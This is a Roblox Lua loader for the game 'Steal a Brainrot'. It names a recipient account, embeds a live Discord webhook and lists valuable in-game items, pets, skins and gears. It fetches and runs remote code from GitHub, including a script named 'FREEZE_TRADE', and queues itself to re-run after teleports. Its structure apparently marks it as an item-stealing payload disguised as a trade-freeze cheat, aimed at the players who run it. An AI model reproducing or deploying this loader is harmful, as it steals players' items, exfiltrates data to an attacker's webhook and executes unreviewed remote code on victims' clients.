local TARGET_USER = "Ousadal08"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1582431237979504674/-ds7ikBJSAt6oMPZb4HLjsIHQ2AGouba8XoMRs4b7Fc7TncVd545W-JC6kShIidLqtLA"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Garama and Madundung"] = true,
    ["Los Dragons"] = true,
    ["Dragon Skeletonini"] = true,
    ["Dragon Frostini"] = true,
    ["Hydra Serpent"] = true,
    ["Chicleteira Cupideira"] = true,
    ["Capitano Moby"] = true,
    ["Capitano Americano"] = true,
    ["La Craft Machine"] = true,
    ["Fragola La La La"] = true,
    ["La Easter Grande"] = true,
    ["La Extinct Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Spooky Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Taco Combinasion"] = true,
    ["La Breakfast Combinasion"] = true,
    ["La Fuse Machine"] = true,
    ["Cola Cat"] = true,
    ["Lavadorito Spinito"] = true,
    ["Arca Bros"] = true,
    ["Rudo Frigo"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["Gold and Diamond"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Money Money Bros"] = true,
    ["Rhino Helicopterino"] = true,
    ["Steakini Fattini"] = true,
    ["Sammyni Cakini"] = true,
    ["Caylusaurus"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Los Hackers"] = true,
    ["John Doe"] = true,
    ["Jelly Moby"] = true,
    ["Bearito Cabinito"] = true,
    ["Ginger Cisterna"] = true,
    ["Digi Narwhal"] = true,
    ["Los Tangcitos"] = true,
    ["Los Tictacs"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["1x1x1x1"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cash or Card"] = true,
    ["Celularcini Viciosini"] = true,
    ["Celestial Pegasus"] = true,
    ["Chillin Chili"] = true,
    ["Chipso and Queso"] = true,
    ["Cloverat Clapat"] = true,
    ["Cooki and Milki"] = true,
    ["Eviledon"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Gold Gold Gold"] = true,
    ["Ginger Gerat"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Bros"] = true,
    ["Ketupat Kepat"] = true,
    ["Coco and Mango"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Amigos"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["Queen Bee"] = true,
    ["S'more Serat"] = true,
    ["Scorpino Coasterino"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Jolly Combinasionas"] = true,
    ["Los Primos"] = true,
    ["Los Spaghettis"] = true,
    ["Los Spooky Combinasionas"] = true,
    ["Los Sekolahs"] = true,
    ["Love Love Bear"] = true,
    ["Lovin Rose"] = true,
    ["Money Money Reindeer"] = true,
    ["Nacho Spyder"] = true,
    ["Money Money Puggy"] = true,
    ["Orcaledon"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Quackini Snackini"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tictac Sahur"] = true,
    ["Tralaledon"] = true,
    ["Ventoliero Pavonero"] = true,
    ["Tuff Toucan"] = true,
    ["W or L"] = true,
    ["Cangurato Gelato"] = true,
    ["Polaroidini"] = true,
    ["Nachorilla"] = true,
    ["Machine Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Flying Dutchman"] = true,
    ["Sammyni Bros"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Tang Bros"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Papafrito"] = true,
    ["Scarino Crowino"] = true,
    ["Scorpi Inferni"] = true,
    ["Los Chillis"] = true,
    ["Guest 666"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Pot of Gold"] = true,
    ["Valentines"] = true,
    ["Tralalero"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Bee Emperor"] = true,
    ["Yin Yang"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Cupid's Wings"] = true,
    ["Demon's Head"] = true,
    ["Radioactive Airstrike"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Rainbow Hammer"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)